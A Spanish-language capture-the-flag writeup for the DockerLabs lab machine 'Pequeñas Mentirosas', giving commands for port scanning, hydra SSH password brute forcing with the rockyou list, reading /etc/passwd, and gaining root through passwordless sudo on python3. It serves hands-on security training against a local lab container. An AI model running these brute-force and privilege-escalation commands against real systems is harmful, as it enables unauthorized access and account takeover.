# 🕵️ Writeup — *Pequeñas Mentirosas* (DockerLabs)

> Procedimiento paso a paso según el laboratorio, con comandos explicados.

---

## 1) Escaneo de puertos

**Comando**
```bash
nmap -sS -sV -sc -p- 172.17.0.2
```

**Explicación**
- `-sS`: SYN scan (rápido, semi-abierto).  
- `-sV`: detección de versiones.  
- `-sc`: ejecución de scripts por defecto (equivalente a `-sC`).  
- `-p-`: todos los puertos TCP.  

**Resultado**  
Puertos `22/tcp (SSH)` y `80/tcp (HTTP)` abiertos.

---

## 2) Enumeración web

Al visitar `http://172.17.0.2/`, se muestra una pista:  

**“Encuentra la clave para A en los archivos.”**

Esto sugiere que existe un usuario llamado **a**, por lo que se procede a atacar SSH con ese usuario.

---

## 3) Fuerza bruta SSH – usuario `a`

**Comando**
```bash
hydra -l a -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2 -f -t 4
```

**Explicación**
- `-l a`: usuario `a`.  
- `-P rockyou.txt`: diccionario de contraseñas.  
- `ssh://172.17.0.2`: host y protocolo.  
- `-f`: detener al primer acierto.  
- `-t 4`: 4 hilos concurrentes.  

**Resultado**  
Credenciales válidas encontradas para el usuario `a`.

---

## 4) Acceso como `a`

**Comando**
```bash
ssh a@172.17.0.2
```

Con las credenciales encontradas se accede al sistema como `a`.

---

## 5) Enumeración del sistema

**Comando**
```bash
cat /etc/passwd
```

Esto lista todos los usuarios del sistema.  
Se identifica un usuario interesante adicional: **spencer**.

---

## 6) Fuerza bruta SSH – usuario `spencer`

**Comando**
```bash
hydra -l spencer -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2 -f -t 4
```

**Explicación**
- `-l spencer`: usuario `spencer`.  
- `-P rockyou.txt`: wordlist.  
- `ssh://172.17.0.2`: host y protocolo.  
- `-f`: detener al primer hallazgo.  
- `-t 4`: 4 hilos.  

**Resultado**  
Se obtiene la contraseña de `spencer`.

---

## 7) Acceso como `spencer`

**Comando**
```bash
ssh spencer@172.17.0.2
```

Acceso al sistema con las credenciales encontradas.

---

## 8) Revisión de permisos

**Comando**
```bash
sudo -l
```

La salida muestra que el usuario `spencer` puede ejecutar `/usr/bin/python3` como root **sin contraseña**.

---

## 9) Escalada de privilegios

**Comando**
```bash
sudo python3 -c 'import os; os.system("/bin/sh")'
```

Esto ejecuta Python como root y abre una shell.  
Al verificar con `whoami` e `id`, se confirma que el contexto ahora es root.  

**TTY interactivo (opcional)**
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
